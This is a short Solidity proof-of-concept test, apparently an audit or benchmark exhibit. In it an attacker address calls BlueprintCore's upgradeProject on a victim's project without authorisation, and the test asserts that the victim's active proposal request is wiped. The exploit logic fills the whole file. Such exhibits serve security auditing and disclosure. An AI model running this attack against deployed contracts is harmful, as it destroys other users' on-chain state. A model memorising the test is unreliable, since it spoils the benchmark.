// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(1));

        // Victim creates project + active proposal request
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "no active proposal");

        // Attacker (relayer) unauthorized reset
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (pid));
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Active request invalidated
        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "proposal not reset");
    }
}
